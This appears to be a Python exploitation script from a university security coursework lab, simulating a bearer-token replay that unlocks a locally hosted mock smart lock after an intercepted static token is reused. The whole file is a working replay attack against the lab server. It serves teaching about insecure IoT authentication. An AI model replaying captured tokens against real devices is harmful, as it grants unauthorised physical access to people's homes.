"""
attacker.py
===========
Exploitation script for ELEC0138 Attack 1 simulation.

Simulates the exploitation stage of the attack chain:
    1. Query current lock state.
    2. Demonstrate a rejected attempt with an invalid token (401).
    3. Replay the static bearer token harvested via MitM interception
       (Attack 2) in a crafted HTTP POST request to unlock the device.

The device accepts the replayed token because it enforces no session
binding, rate-limiting, or CSRF protection.

Usage:
    python attacker.py   (lock_server.py must be running first)

Dependencies:
    requests
"""

import sys
import time

import requests

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

TARGET = "http://127.0.0.1:8080"

# Token obtained by intercepting plaintext MQTT traffic in Attack 2.
# Its static nature means it remains valid indefinitely.
INTERCEPTED_TOKEN = "iot-static-token-2024"

HEADERS_VALID = {
    "Authorization": f"Bearer {INTERCEPTED_TOKEN}",
    "Content-Type": "application/json",
}

HEADERS_INVALID = {
    "Authorization": "Bearer wrong-token-123",
    "Content-Type": "application/json",
}


# ---------------------------------------------------------------------------
# Output helpers
# ---------------------------------------------------------------------------

def print_slow(text: str, delay: float = 0.03) -> None:
    """Print text character by character to simulate live terminal output."""
    for char in text:
        print(char, end="", flush=True)
        time.sleep(delay)
    print()


def banner() -> None:
    """Print the simulation banner."""
    print("\n" + "=" * 60)
    print("  ELEC0138 — Attack 1: Unauthorised API Access")
    print("  Stage 2: Exploitation — Bearer Token Replay")
    print("=" * 60 + "\n")
    time.sleep(1)


# ---------------------------------------------------------------------------
# Attack stages
# ---------------------------------------------------------------------------

def query_lock_state() -> str:
    """
    Query the current lock state from the status endpoint.

    Returns:
        Current status string, e.g. "locked" or "unlocked".

    Raises:
        SystemExit: If the server is unreachable.
    """
    print_slow("[*] Querying current lock state...")
    try:
        response = requests.get(f"{TARGET}/api/lock/status", timeout=3)
        response.raise_for_status()
        data = response.json()
    except requests.exceptions.RequestException as exc:
        print_slow(f"[-] Could not reach target: {exc}")
        sys.exit(1)

    print_slow(f"    Device  : {data.get('device', 'unknown')}")
    print_slow(f"    Status  : {data.get('status', 'unknown').upper()}")
    print_slow(f"    Auth required on status endpoint: {data.get('auth_required')}")
    return data.get("status", "unknown")


def attempt_with_invalid_token() -> None:
    """
    Send an unlock request with a random token to demonstrate the 401
    rejection, confirming that some authentication logic is present.
    """
    print_slow("\n[*] Attempting unlock with an invalid token...")
    time.sleep(0.5)

    try:
        response = requests.post(
            f"{TARGET}/api/lock/unlock",
            headers=HEADERS_INVALID,
            json={"action": "unlock"},
            timeout=3,
        )
    except requests.exceptions.RequestException as exc:
        print_slow(f"[-] Request failed: {exc}")
        return

    print_slow(f"    Token used    : {HEADERS_INVALID['Authorization']}")
    print_slow(f"    HTTP response : {response.status_code}")
    print_slow(f"    Server reply  : {response.json()}")
    print_slow(f"    Result        : REJECTED — authentication logic present\n")
    time.sleep(1)


def exploit() -> requests.Response:
    """
    Replay the intercepted static token in a crafted POST request.

    Because no CSRF protection, session binding, or rate-limiting is
    enforced, the device cannot distinguish a replayed token from a
    legitimate request and accepts the command.

    Returns:
        The HTTP response from the unlock endpoint.
    """
    print_slow("[*] Replaying intercepted static bearer token...")
    print_slow(f"    Token  : {HEADERS_VALID['Authorization']}")
    print_slow(f"    Source : harvested via plaintext MQTT interception (Attack 2)")
    print_slow(f"    Note   : token does not expire or rotate\n")
    time.sleep(1)

    print_slow("[*] Crafting HTTP POST request...")
    payload = {"action": "unlock"}
    print_slow(f"    POST {TARGET}/api/lock/unlock")
    print_slow(f"    Headers : {HEADERS_VALID['Authorization']}")
    print_slow(f"    Payload : {payload}\n")
    time.sleep(1)

    print_slow("[*] Sending request...")
    time.sleep(0.5)

    try:
        return requests.post(
            f"{TARGET}/api/lock/unlock",
            headers=HEADERS_VALID,
            json=payload,
            timeout=3,
        )
    except requests.exceptions.RequestException as exc:
        print_slow(f"[-] Request failed: {exc}")
        sys.exit(1)


def report_result(response: requests.Response) -> None:
    """
    Print the outcome of the exploitation attempt.

    Args:
        response: HTTP response returned by exploit().
    """
    print()
    if response.status_code == 200:
        data = response.json()
        print_slow("=" * 60)
        print_slow("  EXPLOITATION SUCCESSFUL")
        print_slow("=" * 60)
        print_slow(f"\n  HTTP status  : {response.status_code} OK")
        print_slow(f"  Server reply : {data}")
        print_slow(f"\n  The smart lock accepted a replayed static token with no")
        print_slow(f"  validation of request origin or session context.")
        print_slow(f"\n  CIA Triad impact:")
        print_slow(f"    Integrity       : VIOLATED — state changed without consent")
        print_slow(f"    Confidentiality : VIOLATED — device control obtained")
        print_slow(f"\n  Check http://127.0.0.1:8080 to confirm lock state change.\n")
    else:
        print_slow(f"[-] Exploitation failed — HTTP {response.status_code}")
        print_slow(f"    {response.json()}\n")


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    banner()
    time.sleep(1)

    print_slow(f"[*] Target           : {TARGET}")
    print_slow(f"[*] Intercepted token: {INTERCEPTED_TOKEN}\n")
    time.sleep(1)

    current_status = query_lock_state()
    print_slow(f"\n[*] Lock is currently: {current_status.upper()}")
    time.sleep(1)

    attempt_with_invalid_token()
    response = exploit()
    report_result(response)